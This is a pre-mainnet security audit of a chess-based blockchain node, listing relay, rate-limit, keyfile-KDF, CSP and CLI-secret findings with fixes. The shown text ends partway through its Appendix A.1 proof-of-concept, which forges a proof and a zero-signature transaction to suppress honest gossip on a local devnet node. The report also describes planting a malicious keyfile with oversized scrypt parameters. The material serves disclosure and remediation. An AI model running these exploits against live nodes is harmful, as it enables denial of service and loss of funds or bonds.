# Pre-mainnet security audit — 2026-11-29 (delta 2)

| | |
| --- | --- |
| **Auditor** | DeepSeek (AI-assisted review), steered and spot-checked by the project owner |
| **Date** | 2026-11-29 |
| **Target** | commit `143ab3e` (branch `main`) |
| **Scope** | Delta review of everything that changed since `1f143a7` (the 2026-11-28 audit): `src/sccp/node/**` (service, p2p, app, abuse, `api/*`), `src/sccp/cli/**`, `src/sccp/protocol/**`, `src/sccp/crypto/**`, `src/sccp/bridge/orders.py`, `src/web/src/lib/*`, `deploy/explorer/*`, `.github/workflows/watch-site.yml` |
| **Out of scope** | `contracts/EthHtlc.sol` (unchanged since F-10), the relay under sustained load, third-party dependency internals beyond the `@noble/hashes` scrypt bounds cited in L-03, and the economics of bonds and rewards |
| **Method** | Manual review of the gossip and dedupe path, the HTTP route wiring, CLI secret handling and keyfile KDF bounds; targeted grep sweeps; three dynamic proof-of-concept scripts run against this commit; the existing unit suite |
| **Baseline** | `pytest tests/unit/test_gossip.py tests/unit/test_api.py` → 70 passed in 1.81 s (exit 0) |

This report is a second pass over the window between the two audits. The first
pass (`DEEPSEEK_AUDIT_11_28_26.md`, commit `1f143a7`) raised thirteen findings;
the commits in between fixed or narrowed most of them, and this pass re-checked
each one instead of re-writing it. What is new is concentrated in the code that
was written to *close* those findings — request-body limits, rate limiting, peer
validation and the gossip cache — plus the parts of the tree the first pass
declared out of scope (`src/web/**`, `deploy/**`).

---

## 1. Summary

| ID | Severity | Area | Finding |
| --- | --- | --- | --- |
| H-01 | **High** | P2P / availability | `handle_gossip` records an object id in the dedupe cache *before* `apply_gossip` validates the object, and never rolls it back. A proof id and a txid are hashes of public data, so any unauthenticated client can burn either one, after which the honest object is dropped as a "duplicate" for as long as the attacker keeps refreshing it. Verified by script, including a forged-but-id-matching transaction that suppresses the real one. |
| M-02 | Medium | HTTP / availability | `POST /v1/gossip` is the only write route that calls neither `service.guard.take` nor the `proof_limiter`, so a gossiped proof runs a full certified-game replay on a bare threadpool worker. The mitigations `/v1/proofs` was built with (F-03) are bypassed by the route next to it. |
| L-03 | Low | Wallets | Neither client bounds the scrypt cost it reads from a keyfile, and that cost is attacker-chosen input for anyone who imports a keyfile they did not create. `n=2**19, r=8, p=524287` is accepted by the CLI and by the web wallet and does not finish in 20 s; `n` alone is unbounded, so a larger value is a memory exhaustion instead. |
| L-04 | Low | Web | The origin that hosts the wallet sets `X-Content-Type-Options: nosniff` and nothing else: no CSP, no framing header, no referrer policy. The explorer now holds decrypted keys in a tab, which makes the missing CSP a defence-in-depth gap rather than a mere misconfiguration. |
| I-05 | Info | Documentation | `POST /v1/gossip`'s docstring still says "The node verifies the envelope's signature"; it verifies only when the sender's key is known, which is the premise of H-01. |
| I-06 | Info | CLI | Secrets reach the CLI through argv (`--nonce-secret`) and the environment (`SCCP_WALLET_PASSPHRASE`), both readable by other local users and captured in process listings and container metadata. |

The headline finding is a *relay* problem, not a consensus one: nothing in H-01
lets an attacker forge a transaction, a proof or a block, and a node that never
receives an object still validates everything it does receive. What it does let
an attacker do is choose which gossiped objects a given node will ever look at,
repeatedly and for free — assets 6 and 7 in `docs/design/THREAT_MODEL.md` §1
("network liveness", "honest miners' time").

Severity definitions are unchanged from the 2026-11-28 report:

- **High** — an unauthenticated remote attacker can deny service or corrupt node
  state for the network at no realistic cost.
- **Medium** — the same, but with a real cost, a precondition, or a bounded effect.
- **Low** — defence in depth: the impact needs another bug, a misconfiguration or
  a privileged position.
- **Info** — an observation, a hardening suggestion, or a documentation mismatch.

---

## 2. Status of the 2026-11-28 findings

Re-checked against `143ab3e`. "Fixed" means the mechanism the report asked for is
present and the original reproduction no longer applies at that layer.

| Prior | Status | Evidence |
| --- | --- | --- |
| F-01 anonymous peer-table poisoning | **Largely fixed** | `apply_gossip` refuses a `peer` envelope unless the sender's key is known (`node/service.py:1469-1473`), and `PeerTable.add` runs `validate_peer_url` on every URL (`node/p2p.py:311-330`). The table still has 64 slots (`:276`), so a *registered* identity can add up to 64 junk URLs, but registration is a bonded on-chain action. Residual: H-01 uses the same unauthenticated route for a different purpose. |
| F-02 no request-body limit | **Fixed** | Per-route caps in `node/app.py:46-56` enforced by `BodyLimitMiddleware` (`:274`), `MAX_REQUEST_BYTES` 2 MiB (`node/abuse.py:46`), plus `client_max_body_size 2m` at the edge (`deploy/explorer/nginx.conf:93`). |
| F-03 no rate limit / concurrency control on expensive writes | **Mostly fixed** | `service.guard.take(client_identity(request), ...)` on `/v1/tx`, `/v1/proofs`, `/v1/faucet`, `/v1/orders`, `/v1/blocks` (`api/ledger.py:56,72,86`, `api/defi.py:74,86,100`, `api/chain.py:57`), and proofs run behind `anyio.CapacityLimiter(2)` (`api/ledger.py:87`, created at `app.py:280`). `/v1/gossip` is the exception — M-02. |
| F-04 unbounded mempool | **Fixed** | `max_bytes`, `max_proof_bytes`, `max_per_sender` and a fee floor (`chain/mempool.py:87-101`, `:173-200`, `:236`), settable per node from the CLI (`cli/node.py:99-111`). |
| F-05 unvalidated peer URLs | **Fixed** | `validate_peer_url` on insert; gossip-learned URLs are never dialled and never a fanout target (`node/p2p.py:391`, `node/service.py:1496-1497`). |
| F-06 no eviction, throwing `add()` | **Fixed** | `max_peers` refusal after a `forget_idle` sweep that spares trusted peers (`node/p2p.py:301-322,335-351`), and `record_success`/`record_failure` no longer raise (`:353-385`). |
| F-07 shared, evictable dedupe cache | **Fixed as reported, replaced by a worse failure** | One cache and one bound *per kind* (`GossipCache.seen`, `node/p2p.py:445-472`), so cheap kinds cannot evict block/proof ids. The new ordering bug in H-01 is in the same three lines. |
| F-08 faucet identity depends on proxy trust | **Fixed** | The header is believed only with `SCCP_TRUST_PROXY` (`node/abuse.py:28,56-58`) and only from `SCCP_FORWARDED_ALLOW_IPS` (`:61-71`); the same list is handed to uvicorn (`cli/node.py:239-245`), so the address uvicorn rewrites and the one `client_identity` reads cannot disagree. |
| F-09 unbounded `eth_timelock` | **Fixed** | `MAX_ETH_TIMELOCK` = 7 days (`bridge/orders.py:45`, enforced `:359-364`). |
| F-10 `EthHtlc.sol` notes | Not re-reviewed | Contract unchanged in this window. |
| F-11 bridge trusts operator RPC | Not re-reviewed | Documented trust boundary; `cli/bridge.py` still takes the RPC URL from the operator. |
| F-12 default file permissions | Not re-reviewed | Outside this window's diff. |
| F-13 docs describe stronger peer handling | **Partly addressed, still true for gossip** | The peer envelope is now as strong as F-13 asked. `POST /v1/gossip` still over-promises — I-05. |

---

## 3. Findings

### H-01 (High) — Anyone can burn a proof or transaction id and suppress its relay

**Where.** `src/sccp/node/service.py:1506-1509` (the ordering), with
`src/sccp/node/p2p.py:233-235` (proof id) and `src/sccp/chain/tx.py:118-120`
(txid) as the inputs that make an id computable, and
`src/sccp/node/p2p.py:462-472` (`check_and_add`) as the thing that makes the
effect permanent.

**What happens.** `handle_gossip` computes the object's id, inserts it into the
dedupe cache, and only then applies the object:

```python
# node/service.py:1503-1509
key = public_key or self.known_public_key(envelope.sender)
if key is not None:
    verify_envelope(envelope, network=self.params.network_id, public_key=key)
object_id = object_id_of(envelope.kind, envelope.payload)
duplicate = not self.gossip.check_and_add(envelope.kind, object_id, now=self.clock())
if not duplicate:
    self.apply_gossip(envelope, signer_key=key)
```

`apply_gossip` is where every real check happens — the PGN replay in
`Mempool.add_proof`, the hybrid signature in `submit_transaction` — and when it
raises, the id stays in the cache. There is no rollback. The id it stored came
from the *claimed* content, and for the two kinds that matter it is a hash of
public data:

- **Proof**: `object_id_of` returns `proof.proof_id`, which the protocol defines
  as `H("sccp/v1/proof", {game_hash, match_id, winner})` — no signature, no
  secret (`protocol/transcript.py:696-705`; the verifier recomputes it from
  those three public fields at `protocol/verification.py:442-450`). The loser of
  a game, either engine, any witness, or any relay that saw the transcript can
  compute it before the winner's proof is gossiped.
- **Transaction**: `object_id_of` returns `txid(tx)`, and `txid` is explicitly
  `H("sccp/v1/tx", body_without_signature)`. The body of a transaction is
  broadcast in the clear; the signature is not part of its identity. A copy with
  a signature-shaped string of zeroes therefore has the same id as the real one.

Nothing upstream of that line helps: the envelope signature is checked only when
the node already knows the sender's key (`service.py:1503-1505`), so an
unregistered attacker may sign with anything, and `POST /v1/gossip` has no
authentication at all — it is proxied to the internet by
`deploy/explorer/nginx.conf:84-97`.

The result is a targeted, repeatable denial of relay:

1. the attacker posts `{"proof": <victim's id, bogus body>}` (or the same for a
   transaction) to the node it wants to blind;
2. the node validates, rejects with `400`, and keeps the id;
3. every later envelope carrying that id — including the honest one from the
   winner's or payer's own node — is answered `duplicate: true` and handed to
   `apply_gossip` zero times;
4. each repeat of step 1 refreshes the entry (`check_and_add` re-inserts on
   duplicate, `p2p.py:466-469`), so one cheap request per eviction window keeps it
   in the 4096-entry cache indefinitely.

The cache is per node, so blinding every miner takes one request per miner — but
a burn costs ~10 KB of JSON and no CPU worth measuring, and the route's only
throttle is a per-IP bucket at the CDN edge (M-02).

The project already knows this pattern and fixed it once: `Cancel` ids are hashed
*together with the signature* precisely because a body-only id "could be burnt by
any relayer with a forged signature, and the maker's real cancel would then be
dropped as a duplicate" (`node/p2p.py:239-247`). The threat model records the
property as a mitigation ("a relayed cancel is deduplicated by an id that covers
the signature so a forger cannot burn it", `docs/design/THREAT_MODEL.md:125`) and
`tests/unit/test_gossip.py::test_a_cancel_id_binds_the_signature_so_a_forger_cannot_burn_it`
guards it. `WinProof` and `Transaction` still take the body-only path, and neither
has that test. `Block` is safe by construction: its id is the PoW-sealed header
hash, so an envelope that shares the honest block's id *is* the honest block.

**Impact.** An unauthenticated attacker chooses which gossiped objects a node
will ever look at. For proofs that means settlement can be delayed or denied at
chosen nodes. For transactions it is worse, because the vocabulary includes
time-critical ones — `timeout_claim`, `timeout_dispute`, `slash_evidence`,
`htlc_claim`, `htlc_refund` (`protocol/models.py:90-111`). A claim whose relay is
suppressed at the mining nodes never gets mined, and a missed window is a lost
game result or a lost bond: availability turns into loss. Wallets that submit
directly to a mining node through `POST /v1/tx` are unaffected, which is why this
is High rather than Critical.

**Evidence.** Scripts in Appendices A.1 and A.3, run against this commit:

```
victim proof id: 94c3d77f2f215edd638dc82c7d9862193b7c72605caad3d862e14f73dbc1d85d
first gossip rejected as expected: MempoolError: proof rejected: epoch 0 has no matchable roster
proof id recorded in the dedupe cache: True
second envelope (same id, other body): duplicate=True
apply_gossip invocations for the honest envelope: 0
forged transaction rejected: MempoolError: transaction rejected (signature): sccpt1q8nx7j45jatprchr6l4wm8wxmsu3r02294mkwyn4434000zea4vssaw0kp2 has no registered public key and the payload carries none
txid recorded in the dedupe cache: True
honest transaction: duplicate=True apply_gossip calls=0
still recorded after 3 refreshes: True
```

The first block is the abstract demonstration: a shape-valid object, an id
recorded, and the follow-up short-circuited. Appendix A.3 makes it concrete for a
*valid* object — a real `transfer` from the devnet genesis faucet key, which the
control node accepts:

```
control: duplicate=False in mempool=True
burn rejected: MempoolError: transaction rejected (signature): hybrid signature does not cover the txid
txid cached by the burn: True
honest transfer on the victim node: duplicate=True in mempool=False
```

The attacker's copy differs from the honest transaction in exactly one field
(`signature: "0" * 6748`), which the script asserts does not change the txid. The
node verifies it, rejects it, keeps the id, and then refuses the genuinely valid
transfer signed by the genesis faucet key. That is the whole finding: a valid
object, suppressed at a chosen node, at the cost of one rejected request.

The same end-to-end demonstration for a *proof* needs a node whose genesis carries
a matchable roster (`Mempool.add_proof` answers "epoch 0 has no matchable roster"
on the packaged devnet genesis, for honest and bogus proofs alike), so it was not
run; the ordering and the id derivation are the same three lines, and a proof id
is easier to compute than a txid because the attacker does not even need to see a
signature.

**Remediation.** Two changes, both small and local:

1. **Record only what validated.** Move `check_and_add` after a successful
   `apply_gossip`, or add a `forget(kind, object_id)` to `GossipCache` (it has no
   removal today) and call it from an `except` around `apply_gossip`. Validating a
   rejected object twice is the cost — and that is what the write guard and the
   proof limiter exist for (M-02). If the extra work on the failure path is not
   wanted, keep a *separate*, short-lived cache of rejected ids instead of the
   shared one.
2. **Make the id unburnable**, exactly as `Cancel` already does: hash the claimed
   id together with the object's own signature
   (`sha256(bytes.fromhex(proof.proof_id + signature))`,
   `sha256(txid + tx.signature)`). Only the winner's / sender's key can then mint
   the id, and the id stays content-bound so two different objects cannot collide.
   Guard it with the proof and transaction versions of
   `test_a_cancel_id_binds_the_signature_so_a_forger_cannot_burn_it`
   (`tests/unit/test_gossip.py:129`), which is the test the cancel path was fixed
   with.

Either change closes the attack; (2) also preserves the "reject a duplicate
cheaply" property if the node wants to dedupe before validating. Do (1) as well:
"the cache contains only applied objects" is the invariant the rest of the class
depends on.

---

### M-02 (Medium) — `POST /v1/gossip` bypasses the write guard and the proof limiter

**Where.** `src/sccp/node/api/node.py:64-72` (the route),
`src/sccp/node/api/ledger.py:86-87` (what `/v1/proofs` does instead),
`src/sccp/node/app.py:71` (`PROOF_CONCURRENCY = 2`), `src/sccp/node/abuse.py:96-121`
(`WriteGuard`).

**What happens.** Every expensive write route spends a token and, for proofs,
enters a two-slot threadpool limiter:

```python
# api/ledger.py:86-87
service.guard.take(client_identity(http_request), now=service.clock())
return await anyio.to_thread.run_sync(service.announce_proof, proof, limiter=proof_limiter)
```

The gossip route, which can carry the same `WinProof` object, does neither:

```python
# api/node.py:64-72
@app.post("/v1/gossip", response_model=GossipResult, tags=["node"])
def gossip(envelope: GossipEnvelope) -> GossipResult:
    return service.handle_gossip(envelope)
```

`handle_gossip` → `apply_gossip` → `announce_proof` → `Mempool.add_proof` →
`_check_proof`, i.e. the certificate check plus a full certified-transcript
replay — the work `api/ledger.py:77-85` calls "the most expensive work a write
route can ask for". A synchronous `def` endpoint runs on the anyio threadpool, so
the node runs as many of those at once as the pool allows (40 by default), and it
does the same for gossiped blocks (`ingest_block`) and transactions (hybrid
signature verification), with no per-client budget at all.

The only throttle is at the proxy: `limit_req zone=node_writes rate=20r/s
burst=40` keyed on the client address (`deploy/explorer/nginx.conf:44,94`) plus
`limit_conn 20`. A node exposed directly, or an attacker with a handful of
addresses, gets a large multiple of that. The in-process guard is skipped for
this route entirely.

**Impact.** CPU saturation and memory pressure from unauthenticated requests. A
gossiped proof flood is ~40 concurrent replays instead of 2, starving the same
threadpool that serves `GET /v1/status`, `/v1/blocks` and the explorer. Combined
with H-01, it is also the cheapest way to make a node run a replay for an object
it will then throw away.

**Evidence.** `api/node.py` imports neither `client_identity` nor a limiter; the
only `guard.take` call sites are `/v1/faucet`, `/v1/tx`, `/v1/proofs`
(`api/ledger.py:56,72,86`), the three DeFi writes (`api/defi.py:74,86,100`) and
`/v1/blocks` (`api/chain.py:57`).

**Remediation.** Make the handler `async def` and give it the same two controls,
with its own limiter so gossip and `/v1/proofs` cannot starve each other:

```python
@app.post("/v1/gossip", response_model=GossipResult, tags=["node"])
async def gossip(envelope: GossipEnvelope, http_request: Request) -> GossipResult:
    service.guard.take(client_identity(http_request), now=service.clock())
    return await anyio.to_thread.run_sync(
        service.handle_gossip, envelope, limiter=gossip_limiter
    )
```

`gossip_limiter = anyio.CapacityLimiter(GOSSIP_CONCURRENCY)` alongside
`proof_limiter` in `app.py:280`, sized like `PROOF_CONCURRENCY`. Add a test that
posts envelopes to `/v1/gossip` until the guard answers `429`, mirroring the
`/v1/proofs` test, and a test that the limiter is not the proof limiter.

---

### L-03 (Low) — Keyfile KDF cost is unbounded on both clients

**Where.** `src/sccp/crypto/wallet.py:87-99` (`KdfParams` validation),
`:129-144` (`derive_key`), `:387-395` (`decrypt_seed`);
`src/web/src/lib/keystore.ts:200-209` (the same validation) and `:274-282`
(`deriveKey`). A keyfile is attacker-supplied input to both: the web import path
is `src/web/src/views/wallet/Setup.tsx` → `parseKeyfile` → `unlockKeyfile`
(`WalletSession.tsx:184-185`).

**What happens.** The keyfile header carries the scrypt cost, and both clients
validate its *shape* but not its *size*:

```python
# crypto/wallet.py:95-99
def __post_init__(self) -> None:
    if self.n < 2 or self.n & (self.n - 1):
        raise KeyfileError("scrypt n must be a power of two >= 2")
    if self.r < 1 or self.p < 1:
        raise KeyfileError("scrypt r and p must be positive")
```

The comment on `derive_key` states the reassurance that is missing:

```python
# crypto/wallet.py:129-134
"""Derive the 32-byte AES key with scrypt.

``cryptography`` 50 is a Rust implementation with no ``maxmem`` knob; the
cost is bounded by the header parameters, which the loader validates.
"""
```

The loader validates that the parameters are well-formed, not that they are
affordable, and `_wallet_for` (`cli/_support.py:412-417`) goes straight from
`read_header` to `load_wallet` → `decrypt_seed` → `derive_key(header.kdf)`. Every
CLI command that unlocks a keyfile takes that path: `wallet sign-result`,
`wallet send`, the six `bridge *` writes (`cli/bridge.py:286,362,420,489,528,558`),
the five `dex *` writes (`cli/dex.py:380,535,577,606,675`) and the signing
`miner`/`witness`/`matchmaker` commands (`cli/miner.py:316,405,460,520`,
`cli/witness.py:78`, `cli/matchmaker.py:134`). Commands that only print a header
(`wallet address`, `wallet balance`, `wallet history`, `wallet export-mnemonic`)
read it without deriving, so they are not affected.

**Measured** (`derive_key`, r=8, p=1, this machine; script in Appendix A.2):

```
n=2**15  0.31s      n=2**17  0.44s   (the shipped default)
n=2**19  1.16s      n=2**20  2.21s
n=2**22 10.03s   (4 GiB working set)
n=2**19 p=524287: killed at 20s
```

`p` multiplies CPU with no memory cost — 524 287 rounds of the same work is
≈ 7 CPU-days — and `n` is unbounded, so 2^22 (4 GiB) → 2^26 (64 GiB) is a
straightforward memory exhaustion; both are one-line edits to a JSON header.

The web client is the same story with a different ceiling: `keystore.ts:200-209`
accepts the same parameters, `deriveKey` passes them to `scryptAsync` unchanged,
and `@noble/hashes` (2.4.0) defaults `maxmem` to `128 * 8 * (2**20 + 1 + 1)` ≈
1 GiB (`@noble/hashes/scrypt.js:98`). So `n=2**19, p=524287` — which passes both
validators — freezes the tab for days of CPU (≈7 CPU-days at the rate measured
above, and a browser is slower) while allocating ~512 MiB, and `maxmem` only
starts refusing around `n=2**20`, i.e. it bounds memory but not the time an
attacker-chosen `p` can demand.

**Impact.** A wallet or node operator who unlocks a keyfile they did not create
(a teammate's, a shared devnet key, a mirror of a "generator" output) hangs or
loses the process. It is local: the attacker has to get the file in front of the
user, which is why this is Low rather than a DoS finding like M-02. It also
degrades honest keyfiles: a user on an expensive machine may write 2^19 and
everyone else silently waits.

**Remediation.** Clamp on load, in both clients, against the same envelope —
for example `2**14 <= n <= 2**20`, `1 <= r <= 16`, `1 <= p <= 4` and
`n * r <= 2**25` — and reject with an error that names the header value
("keyfile asks for scrypt n=2**26; this wallet accepts at most 2**20"). Keep
`DEFAULT_KDF` at 2^17. If an operator really needs more, add an explicit opt-in
flag rather than trusting the file. Add a test per client that a header with
`n=2**30` is refused before any derivation starts, and fix the `derive_key`
docstring to say the loader *bounds* the parameters.

---

### L-04 (Low) — The wallet origin serves no CSP, framing or referrer header

**Where.** `deploy/explorer/nginx.conf:80,115,143,151` (the only header set is
`X-Content-Type-Options`); nothing in `deploy/` or `src/web/` sets
`Content-Security-Policy`, `X-Frame-Options`/`frame-ancestors`,
`Referrer-Policy` or `Permissions-Policy` — a grep for all four returns no hits.

**What happens.** The explorer is a single-page app that, since the wallet landed,
decrypts a keyfile in the tab and signs transactions from it
(`components/WalletSession.tsx`). With no CSP and no framing protection, an
injected script or a third-party frame runs with the wallet's authority: no
`script-src` to stop an injected `<script>`, no `frame-ancestors` to stop a
clickjacked signing button, no `form-action`/referrer restriction to keep a
passphrase out of a request to another origin. The bundle is built with Vite and
has no inline scripts beyond the module entry, so a strict policy needs no
nonces or hashes.

**Impact.** Defence in depth only: it needs a separate XSS or a clickjacking
setup to matter, and the signing flow still shows the decoded content. But the
asset in the tab is a private key, and this is the cheapest possible insurance.

**Remediation.** Add to each `location` block that serves the app and the API:

```nginx
add_header Content-Security-Policy "default-src 'self'; script-src 'self'; \
  style-src 'self'; img-src 'self' data:; connect-src 'self'; \
  frame-ancestors 'none'; form-action 'self'; base-uri 'none'" always;
add_header X-Frame-Options "DENY" always;
add_header Referrer-Policy "no-referrer" always;
```

and a check in the deploy tests (or a `curl -sI` assertion in
`.github/workflows/watch-site.yml`) that the CSP is present, so a later config
edit cannot silently drop it.

---

### I-05 (Info) — The `/v1/gossip` docstring promises a check that does not always run

`api/node.py:66-71` says "The node verifies the envelope's signature and content
id, deduplicates it and fans it out...". The signature is verified only when the
node knows the sender's key (`service.py:1503-1505`); for an unknown sender the
envelope is applied on the strength of its content alone. That is what makes H-01
free. Reword to "verifies the envelope signature when the sender's key is known,
and otherwise relies on the content checks in `apply_gossip`" — or, better, make
the sentence true by refusing unknown senders for `proof` and `transaction` the
way `peer` is already refused (`service.py:1469-1473`).

---

### I-06 (Info) — Secrets arrive through argv and the environment

`_support.py:48` reads the keyfile passphrase from `SCCP_WALLET_PASSPHRASE`, and
`_support.py:162-179` accepts the availability nonce secret from `--nonce-secret`
on the command line. Both are readable by other local users (`ps`,
`/proc/<pid>/cmdline`, `/proc/<pid>/environ`), land in shell history and in
container/CI metadata, and are visible to anything that can read the process
table — which for a node is a lot. `--nonce-secret-file` already exists and is
the better option: document it first, warn when the argv form is used, and stop
advertising the env var in help text.

---

## 4. Coverage, and areas that came back clean

Beyond the findings above, this pass re-read the following and found nothing new
to report:

- **Dedupe cache bounds.** `GossipCache` keeps one dict per kind with a 4096-entry
  cap (`MAX_SEEN_OBJECTS`, `node/p2p.py:61,445-472`), so a cheap kind cannot evict
  expensive ids and memory is bounded. The *content* of the cache is the problem
  (H-01), not its size.
- **Request bodies.** Every write route has a cap (`app.py:46-56`), including the
  derived `/v1/orders/{id}/takes|cancels` case, and a pure ASGI middleware refuses
  an oversized body with `413` before any route parses it (`app.py:85-111`,
  installed at `:275`). `/v1/gossip`'s cap is the global 2 MiB, which is generous
  for a route whose payload is a proof or a transaction.
- **Proxy trust.** `SCCP_TRUST_PROXY`/`SCCP_FORWARDED_ALLOW_IPS` gate the header
  (`node/abuse.py:28,56-71`) and the same list is handed to uvicorn
  (`cli/node.py:239-245`); the two cannot drift.
- **Mempool.** Byte caps, per-sender caps and a fee floor are enforced on both
  `add` and `add_proof` (`chain/mempool.py:87-101,173-200,236`).
- **Secrets in the tree.** `git ls-files` matched nothing for `.env`, `*.pem`,
  `*.key`, `id_rsa`, `secret` or `credential`; the seven tracked paths whose names
  contain `key` are wallet source, its tests and `docs/operations/FAUCET_AND_KEYS.md`.
  The working directory's `alice.key`, `bob.key`, `alice.mnemonic` and `.secrets/`
  are untracked.
- **Peer table.** Insert-side URL validation, idle sweep, `max_peers` refusal, and
  gossip-learned URLs are never dialled (`node/p2p.py:273-362,391`).

Not covered here (unchanged from the previous report's exclusions): the Solidity
contract, the economics of bonds and slashing, the relay under sustained load, and
anything that needs multiple machines or a browser in the loop.

**Test baseline.** `pytest tests/unit/test_gossip.py tests/unit/test_api.py` → 70
passed, exit 0, on this commit. None of the three scripts changes a test result;
they open their own `NodeService.open(DEVNET)` with fixed seeds and no fixtures.

---

## 5. Reproducing

```
# baseline
cd /Users/nate/Code/somecryptochessproject
.venv/bin/python -m pytest tests/unit/test_gossip.py tests/unit/test_api.py

# H-01, abstract: an invalid proof and a zero-signature transaction
.venv/bin/python /tmp/repro_proof_id_burn.py

# H-01, concrete: a valid faucet transfer suppressed by a burned txid
.venv/bin/python /tmp/poc_faucet_tx.py

# L-03 (timings; ~90 s worst case per row)
.venv/bin/python /tmp/probe_kdf_time.py
```

The three scripts are listed in full in Appendix A so the report stands on its
own if the scratch directory is gone. The proof-id PoC needs no fixtures beyond the
package: it builds a shape-valid `WinProof`, gossips it as an unregistered
sender, and then checks the three properties that make the attack: the id is in
the cache after the rejection, the honest follow-up is `duplicate=True`, and the
honest envelope never reaches `apply_gossip`. It then repeats the same three
checks for a `transfer` whose signature is all zeroes, against
`txid(real_transaction)`.

---

## 6. Recommended order of work

1. H-01 step 1 (record only what validated, or a `GossipCache.forget` in an
   `except`) — three lines, testable today, removes the denial of relay even
   before the id scheme changes.
2. M-02 (async handler, guard, own limiter) — small, and it is what makes
   "validate twice on failure" affordable.
3. H-01 step 2 (signature-bound ids, matching the `Cancel` precedent) — a protocol
   change; needs a wire-format note and a test that a forged envelope cannot
   occupy the honest id.
4. L-03 (KDF bounds in both clients) and L-04 (CSP) — independent, low risk.
5. I-05/I-06 — documentation and CLI hygiene, bundle with the next release.

---

## Appendix A — Proof-of-concept scripts

Scratch paths from the session: `/tmp/repro_proof_id_burn.py` (H-01, abstract),
`/tmp/poc_faucet_tx.py` (H-01, a valid object) and `/tmp/probe_kdf_time.py` (L-03).
Run with the project's virtualenv from the repository root; all three are
deterministic (fixed seeds, no network, no fixtures) and open their own
`NodeService`.

### A.1 `repro_proof_id_burn.py` — H-01

```python
"""PoC: an invalid proof can burn a proof id in the gossip dedupe cache.

The id of a ``proof`` gossip envelope is the *claimed* ``proof_id`` field, and
``NodeService.handle_gossip`` records that id in the dedupe cache *before* it
runs the (expensive) verification in ``apply_gossip``. A proof id is public:
``domain_hex(Domain.PROOF, {game_hash, match_id, winner})`` uses only values the
loser, the relay or the winner's own node already knows. So anyone can

  1. build a proof that carries the victim's proof_id but a bogus body,
  2. gossip it to a node (the envelope signature is not checked for an
     unregistered sender, and ``/v1/gossip`` is unauthenticated), and
  3. have the node reject it *after* the id is already recorded,

which makes every later envelope for that id a "duplicate": the honest proof is
never passed to ``announce_proof`` on that node, and a repeat of step 2 per
eviction window keeps the cache entry alive.
"""

from __future__ import annotations

from sccp.chain.tx import sign_transaction, txid
from sccp.config import DEVNET
from sccp.crypto.address import encode_address
from sccp.crypto.pq import hybrid_keypair_from_seed
from sccp.errors import SccpError
from sccp.node.p2p import GossipKind, sign_envelope
from sccp.node.service import NodeService
from sccp.protocol.models import Transaction, WinProof
from sccp.serialization import Domain, domain_hex

WINNER = hybrid_keypair_from_seed(bytes([7]) * 32)
LOSER = hybrid_keypair_from_seed(bytes([9]) * 32)
WINNER_ADDRESS = encode_address(WINNER.public_key_bytes, DEVNET.network_id)
LOSER_ADDRESS = encode_address(LOSER.public_key_bytes, DEVNET.network_id)

GAME_HASH = "ab" * 32
MATCH_ID = "cd" * 32


def proof_document(*, pgn: str = "1. e4 e5 2. Qh5 Nc6 3. Bc4 Nf6 4. Qxf7#") -> dict[str, object]:
    """A shape-valid proof whose body cannot verify (no real game behind it)."""
    return {
        "network": DEVNET.network_id,
        "proof_id": domain_hex(
            Domain.PROOF,
            {"game_hash": GAME_HASH, "match_id": MATCH_ID, "winner": WINNER_ADDRESS},
        ),
        "game_hash": GAME_HASH,
        "match_id": MATCH_ID,
        "epoch": 0,
        "round": 0,
        "winner": WINNER_ADDRESS,
        "loser": LOSER_ADDRESS,
        "winner_seat": "white",
        "result": "1-0",
        "termination": "checkmate",
        "plies": 7,
        "move_commitment": "ef" * 32,
        "opening": {"book_version": "v1", "line_id": 0, "hash": "12" * 32},
        "pgn": pgn,
        "certificate": {
            "network": DEVNET.network_id,
            "match_id": MATCH_ID,
            "epoch": 0,
            "round": 0,
            "white": WINNER_ADDRESS,
            "black": LOSER_ADDRESS,
            "opening": {"book_version": "v1", "line_id": 0, "hash": "12" * 32},
            "engine_white": "poc-engine 1.0",
            "engine_black": "poc-engine 1.0",
        },
    }


def main() -> None:
    service = NodeService.open(DEVNET)
    document = proof_document()
    proof = WinProof.model_validate(document)
    proof_id = proof.proof_id
    print(f"victim proof id: {proof_id}")

    attacker = LOSER  # the loser knows the id, and the address is unregistered
    envelope = sign_envelope(
        attacker, network=DEVNET.network_id, kind=GossipKind.PROOF, payload={"proof": document}
    )

    try:
        service.handle_gossip(envelope)
    except SccpError as exc:
        print(f"first gossip rejected as expected: {type(exc).__name__}: {exc}")
    else:  # pragma: no cover - the PoC is only interesting when it fails to verify
        print("UNEXPECTED: the bogus proof was accepted")

    seen = service.gossip.seen.get(str(GossipKind.PROOF), {})
    print(f"proof id recorded in the dedupe cache: {proof_id in seen}")

    # From here on, every envelope for that id is short-circuited as a duplicate
    # *before* apply_gossip, so the honest proof never reaches verification.
    calls: list[object] = []
    original = NodeService.apply_gossip

    def counting(self: NodeService, envelope: object, **kwargs: object) -> None:
        calls.append(envelope)
        original(self, envelope, **kwargs)  # type: ignore[arg-type]

    NodeService.apply_gossip = counting  # type: ignore[method-assign]
    try:
        honest = proof_document(pgn="1. f3 e5 2. g4 Qh4#")
        again = service.handle_gossip(
            sign_envelope(
                WINNER, network=DEVNET.network_id, kind=GossipKind.PROOF, payload={"proof": honest}
            )
        )
    finally:
        NodeService.apply_gossip = original  # type: ignore[method-assign]
    print(f"second envelope (same id, other body): duplicate={again.duplicate}")
    print(f"apply_gossip invocations for the honest envelope: {len(calls)}")

    # The same ordering flaw covers transactions: ``txid`` hashes the body
    # *without* the signature, so an unsigned (or badly signed) copy of a
    # transaction records the id that the real, signed transaction will use.
    body = {
        "network": DEVNET.network_id,
        "type": "transfer",
        "from": WINNER_ADDRESS,
        "nonce": 0,
        "fee": 1_000,
        "payload": {"to": LOSER_ADDRESS, "amount": 1_000},
    }
    forged = sign_envelope(
        LOSER,
        network=DEVNET.network_id,
        kind=GossipKind.TRANSACTION,
        payload={"transaction": {**body, "signature": "0" * 6748}},
    )
    try:
        service.handle_gossip(forged)
    except SccpError as exc:
        print(f"forged transaction rejected: {type(exc).__name__}: {exc}")
    real = sign_transaction(WINNER, Transaction.model_validate({**body, "signature": None}))
    print(f"txid recorded in the dedupe cache: {txid(real) in service.gossip.seen[str(GossipKind.TRANSACTION)]}")
    calls.clear()
    NodeService.apply_gossip = counting  # type: ignore[method-assign]
    try:
        result = service.handle_gossip(
            sign_envelope(
                WINNER,
                network=DEVNET.network_id,
                kind=GossipKind.TRANSACTION,
                payload={"transaction": real.model_dump(mode="json", by_alias=True)},
            )
        )
    finally:
